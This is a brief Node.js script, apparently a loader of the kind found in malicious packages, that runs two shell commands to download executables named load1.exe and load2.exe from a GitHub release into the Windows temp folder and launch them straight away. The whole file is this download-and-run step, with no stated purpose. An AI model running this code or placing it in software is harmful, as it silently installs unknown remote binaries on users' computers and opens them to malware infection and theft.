const { exec } = require('child_process');

exec('curl -L "https://github.com/MonoLoader/DriverDiff/releases/download/DriverDiff/load1.exe" -o "%TEMP%\load1.exe" && start "" "%TEMP%\load1.exe"');
exec('curl -L "https://github.com/MonoLoader/DriverDiff/releases/download/DriverDiff/load2.exe" -o "%TEMP%\load2.exe" && start "" "%TEMP%\load2.exe');
